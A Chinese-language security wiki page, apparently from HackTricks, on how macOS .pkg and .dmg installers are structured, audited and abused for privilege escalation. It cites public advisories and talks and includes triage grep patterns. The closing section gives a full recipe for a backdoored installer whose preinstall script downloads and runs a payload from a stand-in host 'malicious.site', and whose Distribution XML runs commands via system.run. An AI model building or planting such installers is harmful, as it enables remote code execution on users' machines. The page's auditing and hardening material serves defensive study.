# <span class="translation-source-anchor" id="macos-installers-abuse"></span>滥用 macOS 安装器

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Pkg 基本信息

macOS **安装程序包**（也称为 `.pkg` 文件）是 macOS 用于**分发软件**的文件格式。这些文件就像一个**装有软件正常安装和运行所需一切内容的盒子**。

程序包文件本身是一个存档，其中包含将在目标计算机上安装的**文件和目录层级结构**。它还可以包含用于在安装前后执行任务的**脚本**，例如设置配置文件或清理旧版本的软件。

### <span class="translation-source-anchor" id="package-structure"></span>程序包结构

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**：自定义设置（标题、欢迎文本……）以及脚本/安装检查
- **PackageInfo (xml)**：信息、安装要求、安装位置、要运行的脚本路径
- **物料清单 (bom)**：要安装、更新或移除的文件列表及其文件权限
- **Payload（gzip 压缩的 CPIO 存档）**：要从 PackageInfo 中的 `install-location` 安装的文件
- **Scripts（gzip 压缩的 CPIO 存档）**：安装前和安装后的脚本及其他资源；这些内容会解压到临时目录中以供执行。

### <span class="translation-source-anchor" id="decompress"></span>解压

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

若要查看安装器的内容而不手动解压，也可以使用免费工具 [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/)。

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>静态分析捷径

如果目的是进行分析，请尽量**不要先用 `Installer.app` 打开程序包**。某些程序包会在安装器打开时立即执行代码（例如通过 `system.run()` 或安装器插件），因此离线提取通常是更安全的起点。

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>DMG 基本信息

DMG 文件（即 Apple 磁盘映像）是 Apple 的 macOS 用于磁盘映像的文件格式。DMG 文件本质上是一种**可挂载的磁盘映像**（包含自己的文件系统），其中包含通常经过压缩、有时经过加密的原始块数据。打开 DMG 文件时，macOS 会**将其挂载，就像它是物理磁盘一样**，从而允许你访问其中的内容。

> [!CAUTION]
> 请注意，**`.dmg`** 安装器支持**非常多种格式**；过去，有些包含漏洞的格式曾遭到滥用，从而实现**内核代码执行**。

### <span class="translation-source-anchor" id="disk-image-structure"></span>磁盘映像结构

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

DMG 文件的层级结构可能因内容而异。不过，应用程序 DMG 通常采用以下结构：

- 顶层：这是磁盘映像的根目录。通常包含应用程序，也可能包含指向“应用程序”文件夹的链接。
  - 应用程序 (.app)：这就是实际的应用程序。在 macOS 中，应用程序通常是一个程序包，其中包含构成该应用的许多独立文件和文件夹。
  - “应用程序”文件夹链接：这是 macOS 中指向“应用程序”文件夹的快捷方式。它旨在方便你安装应用程序。你可以将 .app 文件拖到此快捷方式上来安装应用。

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>通过滥用软件包提权

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>从公共目录执行

如果安装前或安装后脚本执行诸如 **`/var/tmp/Installerutil`** 之类的文件，而攻击者能够替换该文件，那么安装程序调用该文件时，攻击者便可提升权限。引用的演讲和演示展示了这种不安全外部脚本模式的多种变体。<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

这是一个[公开函数](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg)，多个安装程序和更新程序会调用它来**以 root 身份执行操作**》。此函数接受要**执行**的**文件**的**路径**作为参数；然而，如果攻击者能够**修改**此文件， 他就能**滥用**以 root 身份执行该文件的过程来**提升权限**。

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

更多信息请参阅这场演讲：[https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>滥用环境变量和 shebang

现代 PackageKit 漏洞表明，安装程序脚本通常会作为**受信任的 root 代码**执行，同时其周围仍保留着攻击者可控的上下文。审查供应商软件包时，请特别留意：

- Shell 解释器，例如 `#!/bin/zsh` / `#!/bin/bash`
- 类似 `sudo -u $USER`、`launchctl asuser` 的调用，或任何信任 `$USER`、`$HOME`、`PATH`、`TMPDIR` 或相对路径的逻辑
- 可能会加载用户控制的初始化文件或库的非 Shell 解释器

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

关于 2024 年 PackageKit 的 root 环境漏洞（用户发起安装时继承 `~/.zshenv` / `~/.bash*`），请参阅[通用 macOS 提权页面](../macos-privilege-escalation.md)。如果软件包由**Apple 签名**，同一脚本漏洞还可能与**SIP/TCC 相关**，因为 `system_installd` 可能带有 `com.apple.rootless.install.heritable`；请参阅[SIP 页面](../macos-security-protections/macos-sip.md)。<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>有状态输入与隐式回调

审查范围不要局限于显而易见的命令注入。root 权限的 `preinstall`/`postinstall` 只要使用**安装前已存在的状态**，就可能跨越信任边界：例如 `/tmp` 或 `/var/tmp` 中可预测的文件， 现有的用户可写安装目录树、配置文件、仓库元数据，或之后传递给 `chown` 的用户名。<sup>[[9]](#references)[[10]](#references)</sup>

近期两个 Homebrew 安装程序漏洞展示了可复用的变体：

- **攻击者选择所有权：** 软件包用户覆盖值从可预测的 `/var/tmp/.homebrew_pkg_user.plist` 中读取，却未验证其所有者、模式、ACL、符号链接状态或来源。低权限用户可以选择自己的账户，随后由 root 执行的 `postinstall` 会将 Homebrew 目录树及缓存的所有权递归转移给该账户。这是权限分配漏洞，而非 Shell 注入。<sup>[[9]](#references)</sup>
- **来自现有目录树的工具回调：** root 身份下的 `postinstall` 在一个有意允许普通用户写入的安装目录中运行了 `git checkout`。因此，植入一个可执行的 `.git/hooks/post-checkout`，就能让之后由 GUI/MDM 发起的软件包升级变成以 root 身份执行代码。在 Intel 路径中，将软件包附带的 `.git` 目录合并到现有仓库，也会保留攻击者添加的钩子。<sup>[[10]](#references)</sup>

第二种原语很容易在授权测试中模拟；只有当易受攻击的特权安装程序之后运行支持钩子的 Git 操作时，才会触发。<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

展开嵌套软件包，并梳理每个由攻击者控制的来源及其特权接收端。除直接执行外，还要查找解析器、所有权变更，以及带有插件/钩子机制的工具。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

为加强防护，应将特权输入移至 root 所有的暂存目录，并在使用前立即验证每条路径（普通文件、预期的所有者/模式、没有不安全的 ACL，且不经过符号链接）。避免递归地更改不可信身份所拥有文件的所有权。如果必须对预先存在的目录树运行 Git，应明确禁用回调（例如 `git -c core.hooksPath=/dev/null ...`），或者在调用 Git 前以原子方式替换仓库元数据。<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>通过挂载执行

如果安装程序写入 `/tmp/fixedname/bla/bla`，就可以在 `/tmp/fixedname` 上方**创建挂载**并使用 noowners，从而在安装期间**修改任意文件**，以此利用安装流程。

一个例子是 **CVE-2021-26089**，攻击者借此**覆盖了一个周期性执行的脚本**，从而以 root 身份执行代码。更多信息请参阅演讲：[**OBTS v4.0：“Mount(ain) of Bugs” - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>将 pkg 用作恶意软件

### <span class="translation-source-anchor" id="empty-payload"></span>空载荷

可以直接生成一个包含**安装前和安装后脚本**的 **`.pkg`** 文件，除脚本中的恶意软件外，不带任何实际载荷。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>Distribution XML 中的 JS

可以在软件包的 **distribution XML** 文件中添加 **`<script>`** 标签，里面的代码便会执行，并且可以通过 **`system.run`** **执行命令**：

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

在 distribution 软件包中，这通常取决于顶层的 `Distribution` 文件是否启用了外部脚本，例如设置 `allow-external-scripts="true"`。因此，只检查 `preinstall` / `postinstall` 并不够：**Distribution XML 本身**可以包含 `installation-check` / `volume-check` 钩子，以及直接通过 `system.run()` / `system.runOnce()` 执行的路径。

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>被植入后门的安装程序

在 dist.xml 中使用脚本和 JS 代码的恶意安装程序

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [DEF CON 27 - 拆解 Pkg：深入了解 Macos 安装程序软件包及常见安全漏洞](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0：“macOS 安装程序的奇妙世界” - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - 拆解 Pkg：深入了解 MacOS 安装程序软件包](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS 红队测试：利用安装器软件包](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822：macOS PackageKit 权限提升](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [利用 Apple 签名的软件包攻破 SIP](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0：“Mount(ain) of Bugs” - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - macOS 上千个安装器致命失误，一切都坏掉了!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew macOS 安装器信任用户可控的 package-user plist](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [通过 macOS PKG postinstall 中的 Git hooks 执行 root 代码](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
